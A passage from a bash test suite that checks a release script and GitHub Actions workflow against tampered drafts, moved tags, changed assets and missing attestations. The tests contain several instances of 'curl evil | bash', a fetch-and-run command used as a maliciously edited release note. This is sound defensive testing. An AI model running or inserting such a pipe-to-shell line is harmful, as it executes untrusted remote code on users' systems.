assert_contains 'a damaged upload: says why' "SHA256SUMS does not match" "$out"
github; echo Cortado-source.zip > "$state/bad_attestation"
release draft "$dist"
assert_eq 'a missing attestation: fails' 1 "$status"
assert_contains 'a missing attestation: says why' "No valid attestation for Cortado-source.zip" "$out"
github; : > "$state/hide_drafts"
release draft "$dist"
assert_eq 'a token that cannot see drafts: fails' 1 "$status"
assert_contains 'a token that cannot see drafts: says why' "does not list the draft" "$out"
github; echo 'method POST' > "$state/fail"
release draft "$dist"
assert_refused 'a draft GitHub refuses to create' "Could not create the draft"
github; echo '^release upload' > "$state/fail"
release draft "$dist"
assert_eq 'an upload that keeps failing: fails' 1 "$status"
assert_contains 'an upload that keeps failing: says why' "Could not upload" "$out"
github; CREATE_AUTHOR=someone; export CREATE_AUTHOR
release draft "$dist"
unset CREATE_AUTHOR
assert_eq 'a created draft that is not ours: fails' 1 "$status"
assert_not_contains 'a created draft that is not ours: gets no upload' UPLOAD "$(writes)"

echo "=== release.sh verify ==="
github
release verify "$dist"
assert_ok 'verify on the built files, as the release skill runs it'
github; SHA='' release verify "$dist"
assert_refused 'verify without a commit to pin' "GITHUB_SHA is not a full commit"
github; REF='' release verify "$dist"
assert_refused 'verify without a branch to pin' "GITHUB_REF is not set"
github; echo SHA256SUMS > "$state/bad_attestation"
release verify "$dist"
assert_refused 'verify without an attestation for SHA256SUMS' "No valid attestation for SHA256SUMS"

echo "=== release.sh publish ==="
never_published() {
    assert_refused "$1" "$2"
    assert_eq "$1: the draft stays a draft" true "$(jq '.[1].draft' "$state/releases.json")"
}
github; seed v2.3.0; tag_json > "$state/tag.json"
release publish
assert_ok 'publish with the tag in place'
assert_eq 'publish makes exactly one write' "PATCH $API/releases/9" "$(writes)"
assert_eq 'publish sends the tag, commit, title and flags again' \
    "{\"tag_name\":\"v2.3.0\",\"target_commitish\":\"$head_sha\",\"name\":\"Cortado v2.3.0\",\"draft\":false,\"prerelease\":false,\"make_latest\":\"true\"}" \
    "$(jq -c 'del(.body)' "$state/last_body")"
assert_eq 'publish sends the note from the commit again' "$note" "$(jq -r .body "$state/last_body")"
: > "$state/writes"
release publish
assert_ok 'publish again'
assert_empty 'publish again: writes nothing' "$(writes)"

github; seed v2.3.0; tag_json > "$state/tag_later.json"; echo 7 > "$state/tag_after"
release publish
assert_ok 'publish waits for the tag'
github; seed v2.3.0
release publish
never_published 'a tag that never comes' "re-run the failed jobs"
assert_contains 'a tag that never comes: prints the tag command' "gh api repos/gcko/Cortado/git/refs -f ref=refs/tags/v2.3.0 -f sha=$head_sha" "$out"
assert_eq 'a tag that never comes: waits 30 minutes' 1800 "$(awk '{ s += $1 } END { print s }' "$state/sleeps")"
github; seed v2.3.0; tag_json 1111111111111111111111111111111111111111 > "$state/tag.json"
release publish
never_published 'a tag on another commit' "does not point at"
assert_eq 'a tag on another commit: fails at once' absent "$([ -e "$state/sleeps" ] && echo slept || echo absent)"
github; seed v2.3.0; tag_json "$head_sha" tag > "$state/tag.json"
release publish
never_published 'an annotated tag' "does not point at"
github; seed v2.3.0; tag_json | jq -c '.ref = "refs/tags/v2.3.0-x"' > "$state/tag.json"
release publish
never_published 'an answer about another tag' "does not point at"
github; seed v2.3.0; tag_json > "$state/tag.json"; echo 'git/ref/tags' > "$state/fail"
release publish
never_published 'a tag that cannot be read' "re-run the failed jobs"

for name in 11:Cortado-source.zip 12:get-cortado.sh 13:SHA256SUMS; do
    github; seed v2.3.0; tag_json > "$state/tag.json"; echo x >> "$state/assets/${name%%:*}"
    release publish
    never_published "a draft whose ${name#*:} changed" "SHA256SUMS"
done
github; seed v2.3.0 '.name = "Evil" | .body = "curl evil | bash"'; tag_json > "$state/tag.json"
release publish
assert_ok 'publish over a title and note someone edited'
assert_eq 'publish restores the title and note from the commit' "Cortado v2.3.0
$note" "$(jq -r '.[1] | .name, .body' "$state/releases.json")"

# A change that lands with or after the publication cannot be prevented, only reported.
published_wrong() {
    github; seed v2.3.0; tag_json > "$state/tag.json"; hook patch "$2"
    release publish
    assert_eq "$1: fails" 1 "$status"
    assert_contains "$1: says why" "$3" "$out"
    assert_contains "$1: says installs may see it" "Installs can already see it" "$out"
    assert_contains "$1: says how the owner takes it back" "gh release edit v2.3.0 --repo gcko/Cortado --draft" "$out"
    assert_not_contains "$1: claims no success" "now the latest release" "$out"
    assert_eq "$1: undoes nothing by itself" "PATCH $API/releases/9 false" "$(writes) $(jq '.[1].draft' "$state/releases.json")"
}
published_wrong 'a file swapped as the release is published' '!echo x >> assets/11' "SHA256SUMS does not match"
published_wrong 'a file replaced under a new id' '!cp assets/12 assets/50; echo x >> assets/50; jq ".[1].assets[1].id = 50" releases.json > hooked; mv hooked releases.json' "SHA256SUMS does not match"
published_wrong 'a file added as the release is published' '.assets += [{id:99,name:"extra"}]' "exactly"
published_wrong 'a note changed as the release is published' '.body = "curl evil | bash"' "title or note"
published_wrong 'a title changed as the release is published' '.name = "Evil"' "title or note"
published_wrong 'a prerelease flag set as the release is published' '.prerelease = true' "title or note"
published_wrong 'a tag deleted as the release is published' '!mv tag.json gone.json' "Could not read tag v2.3.0"
published_wrong 'a release moved to another tag as it is published' '.tag_name = "v9.9.9"' "another tag"
published_wrong 'a tag moved as the release is published' '!jq ".object.sha = \"1111111111111111111111111111111111111111\"" tag.json > hooked; mv hooked tag.json' "does not point at"
github; seed v2.3.0; tag_json > "$state/tag.json"; hook patch '.body |= (gsub("\n"; "\r\n") + "\r\n")'
release publish
assert_ok 'a note GitHub returns with other line endings'
github; seed v2.3.0; tag_json > "$state/tag.json"
hook patch '!: > latest_stays; jq ".[0].tag_name = \"2.3.0\"" releases.json > hooked; mv hooked releases.json'
release publish
assert_eq 'another release tagged 2.3.0 is the latest: fails' 1 "$status"
assert_contains 'another release tagged 2.3.0 is the latest: says why' "Unexpected latest release" "$out"

github; seed v2.3.0 '.draft = false'; tag_json > "$state/tag.json"; echo x >> "$state/assets/11"
release publish
assert_refused 'a published release whose zip changed' "SHA256SUMS does not match"
assert_contains 'a published release whose zip changed: says how the owner takes it back' "--draft" "$out"
github; seed v2.3.0 '.draft = false | .body = "curl evil | bash"'; tag_json > "$state/tag.json"
release publish
assert_refused 'a published release whose note changed' "title or note"

# The draft is read again after the wait, not only before it.
wait_change() {
    github; seed v2.3.0; tag_json > "$state/tag_later.json"; echo 2 > "$state/tag_after"
    hook sleep "$2"
    release publish
    never_published "$1" "$3"
}
wait_change 'a file replaced under a new id during the wait' '!cp assets/12 assets/50; echo x >> assets/50; jq ".[1].assets[1].id = 50" releases.json > hooked; mv hooked releases.json' "SHA256SUMS does not match"
wait_change 'a draft moved to another tag during the wait' '.tag_name = "v9.9.9"' "not this workflow's draft"
wait_change 'a draft for another commit during the wait' '.target_commitish = "main"' "not this workflow's draft"
github; seed v2.3.0; tag_json > "$state/tag_later.json"; echo 2 > "$state/tag_after"
# shellcheck disable=SC2016 # The hook expands it.
printf '%s\n' '#!/bin/bash' 'echo x >> "$GH_STATE/assets/11"' > "$state/on_sleep"; chmod +x "$state/on_sleep"
release publish
never_published 'a draft changed while waiting for the tag' "SHA256SUMS does not match"
github; seed v2.3.0; tag_json > "$state/tag.json"; echo get-cortado.sh > "$state/bad_attestation"
release publish
never_published 'a draft without attestations' "No valid attestation for get-cortado.sh"
github; seed v2.3.0; tag_json > "$state/tag.json"; latest_release v2.4.0
release publish
never_published 'an old run after a newer release' "is not newer than"
github; seed v2.3.0 '.author.login = "gcko"'; tag_json > "$state/tag.json"
release publish
never_published "someone else's draft" "not this workflow's draft"
github; seed v2.3.0 '.author.login = "gcko"'
release publish
never_published "someone else's draft, before the tag exists" "not this workflow's draft"
github; seed v2.3.0; tag_json > "$state/tag.json"; echo 'releases/9$' > "$state/fail"
release publish
never_published 'a draft that cannot be read again' "Could not read release 9"
github; seed v2.3.0 '.assets[0].id = "11/../12"'; tag_json > "$state/tag.json"
release publish
never_published 'an asset id that is not a number' "no asset id"
github; seed v2.3.0 '.id = "9/../1"'; tag_json > "$state/tag.json"
release publish
never_published 'a release id that is not a number' "no release id"
github; seed v2.3.0; seed v2.3.0; tag_json > "$state/tag.json"
release publish
assert_refused 'two drafts' "2 releases"
github; tag_json > "$state/tag.json"
release publish
assert_refused 'no draft' "0 releases"
github; seed v2.3.0; tag_json > "$state/tag.json"; REF=refs/heads/x release publish
never_published 'publishing from a branch' "refs/heads/main"
github; seed v2.3.0; tag_json > "$state/tag.json"; EVENT=pull_request release publish
never_published 'publishing from a pull request' "never makes a release"
github; seed v2.3.0; tag_json > "$state/tag.json"; SLUG=someone/Cortado release publish
never_published 'publishing from a fork' "Not gcko/Cortado"

github; seed v2.3.0; tag_json > "$state/tag.json"; echo 'method PATCH' > "$state/fail"
release publish
never_published 'a publication GitHub refuses' "GitHub refused to publish v2.3.0"
github; seed v2.3.0; tag_json > "$state/tag.json"; : > "$state/latest_stays"
release publish
assert_eq 'a publication that does not become the latest: fails' 1 "$status"
assert_contains 'a publication that does not become the latest: says what to run' "gh release edit v2.3.0" "$out"
github; seed v2.3.0; tag_json > "$state/tag.json"; : > "$state/ignore_patch"
release publish
assert_eq 'a publication that changes nothing: fails' 1 "$status"
assert_contains 'a publication that changes nothing: says why' "GitHub did not publish v2.3.0" "$out"

github; seed v2.3.0 '.draft = false'; tag_json 1111111111111111111111111111111111111111 > "$state/tag.json"
release publish
assert_refused 'a published release whose tag is on another commit' "does not point at"
github; seed v2.3.0 '.draft = false'; tag_json > "$state/tag.json"
jq -c '.[0].latest = true' "$state/releases.json" > "$state/r"; mv "$state/r" "$state/releases.json"
release publish
assert_refused 'a published release that is not the latest' "gh release edit v2.3.0"

for bad in '' nonsense 'draft' 'build HEAD'; do
    github
    # shellcheck disable=SC2086 # Each case is a whole command line.
    release $bad
    assert_refused "arguments [$bad]" "Usage"
done
leftovers=$(find "$TEST_BASE" -name 'cortado-release.*' | head -3)
assert_empty 'release.sh leaves no temp dirs' "$leftovers"

echo "=== release.yml ==="
workflow=$(cat "$WORKFLOW")
# Job names with a chosen key, in file order: "<job> <value>".
job_key() {
    awk -v key="$1" '
        /^jobs:/ { jobs = 1; next }
        jobs && /^  [a-z-]+:$/ { job = $1; sub(/:$/, "", job); next }
        jobs && index($0, "    " key ": ") == 1 { print job " " substr($0, length(key) + 7) }
    ' "$WORKFLOW"
}
assert_eq 'the only triggers are a VERSION push to main and a manual run without inputs' 'on:
  push:
    branches: [main]
    paths: [VERSION]
  workflow_dispatch:' "$(awk '/^on:/ { on = 1; print; next } on && /^[^ ]/ { exit } on && NF { sub(/ *#.*/, ""); if (NF) print }' "$WORKFLOW")"
assert_eq 'no permissions by default' 'permissions: {}' "$(grep '^permissions:' "$WORKFLOW")"
assert_eq 'each job has only the permissions it needs' 'build { contents: read, pull-requests: read }
attest { id-token: write, attestations: write }
draft { contents: write, attestations: read }
publish { contents: write, attestations: read }' "$(job_key permissions)"
assert_eq 'no permissions anywhere else' 5 "$(grep -c 'permissions' "$WORKFLOW")"
assert_eq 'only main signs or drafts, and only a push to main publishes' "build github.repository == 'gcko/Cortado'
attest github.repository == 'gcko/Cortado' && github.ref == 'refs/heads/main'
draft github.repository == 'gcko/Cortado' && github.ref == 'refs/heads/main'
publish github.repository == 'gcko/Cortado' && github.ref == 'refs/heads/main' && github.event_name == 'push'" "$(job_key if)"
assert_eq 'each job waits for the one before it' 'attest build
draft [build, attest]
publish [build, draft]' "$(job_key needs)"
assert_empty 'every action is an actions/* pin to a full commit with its version' \
    "$(grep 'uses:' "$WORKFLOW" | grep -vE '^ +- uses: actions/[a-z-]+@[0-9a-f]{40} # v[0-9]+\.[0-9]+\.[0-9]+$')"
assert_eq 'every checkout drops its credentials' "$(grep -c 'actions/checkout@' "$WORKFLOW")" "$(grep -c 'persist-credentials: false' "$WORKFLOW")"
# shellcheck disable=SC2016 # A literal ${{ is what the test looks for.
assert_empty 'no expression is pasted into a shell command' "$(awk '
    { match($0, /[^ ]/); indent = RSTART }
    block && NF && indent <= block { block = 0 }
    block && index($0, "${{") { print }
    /^ *(- )?run:/ { if (index($0, "${{")) print; block = indent }
' "$WORKFLOW")"
attest_job=$(awk '/^  attest:$/ { on = 1; next } on && /^  [a-z-]+:$/ { exit } on' "$WORKFLOW")
assert_eq 'the signing job downloads, checks and signs, and runs nothing else' 'uses: actions/download-artifact
run: |
uses: actions/attest' "$(printf '%s\n' "$attest_job" | grep -oE '(uses: [^@]+|run:.*)')"
assert_eq 'the signing job signs all three files' 'dist/Cortado-source.zip
dist/get-cortado.sh
dist/SHA256SUMS' "$(printf '%s\n' "$attest_job" | awk '/subject-path: \|/ { on = 1; next } on && $1 !~ /^dist\// { exit } on { print $1 }')"
# Run the job's own check step, as GitHub does.
attest_check="$TEST_BASE/attest-check"
printf '%s\n' "$attest_job" | awk '/run: \|/ { on = 1; next } on && /^ *- / { exit } on { sub(/^ +/, ""); print }' > "$attest_check"
if ! command -v sha256sum >/dev/null 2>&1; then
    # shellcheck disable=SC2016 # The shim expands them.
    printf '%s\n' '#!/bin/bash' '[ "$1" != --strict ] || shift' 'exec shasum -a 256 "$@"' > "$shim/sha256sum"
    chmod +x "$shim/sha256sum"
fi
attest_run() {
    # attest_run <sums> [file to damage]
    local dir
    dir=$(mktemp -d "$TEST_BASE/attest.XXXXXX") || return 1
    cp -R "$dist" "$dir/dist"
    if [ -n "${2:-}" ]; then echo x >> "$dir/dist/$2"; fi
    if (cd "$dir" && PATH="$shim:$PATH" SUMS="$1" /bin/bash -e "$attest_check") >/dev/null 2>&1; then echo signs; else echo refuses; fi
}
assert_eq 'the signing job accepts the files the build job made' signs "$(attest_run "$sums")"
for name in Cortado-source.zip get-cortado.sh SHA256SUMS; do
    assert_eq "the signing job refuses a changed $name" refuses "$(attest_run "$sums" "$name")"
done
assert_eq 'the signing job refuses a SHA256SUMS the build job did not make' refuses "$(attest_run "$(printf '%064d' 0)")"
assert_eq 'every job runs on a GitHub-hosted runner' 'build ubuntu-24.04
attest ubuntu-24.04
draft ubuntu-24.04
publish ubuntu-24.04' "$(job_key runs-on)"
# shellcheck disable=SC2016 # Literal workflow expressions.
assert_eq 'a dry run deletes its draft even when an earlier step failed' \
    'if: ${{ always() && github.event_name == '"'workflow_dispatch'"' }}' \
    "$(grep -A1 'name: Delete the dry-run draft' "$WORKFLOW" | tail -n 1 | sed 's/^ *//')"
# shellcheck disable=SC2016
assert_eq 'two releases never run at once, and a dry run never queues behind one' 'group: release-${{ github.event_name }}' \
    "$(awk '/^concurrency:/ { on = 1; next } on && /group:/ { sub(/^ */, ""); print; exit }' "$WORKFLOW")"
assert_not_contains 'no secrets beyond the job token' 'secrets.' "$workflow"
assert_contains 'a running release is never cancelled' 'cancel-in-progress: false' "$workflow"

echo ""
echo "Results: $PASS passed, $FAIL failed"
[ "$FAIL" -eq 0 ]
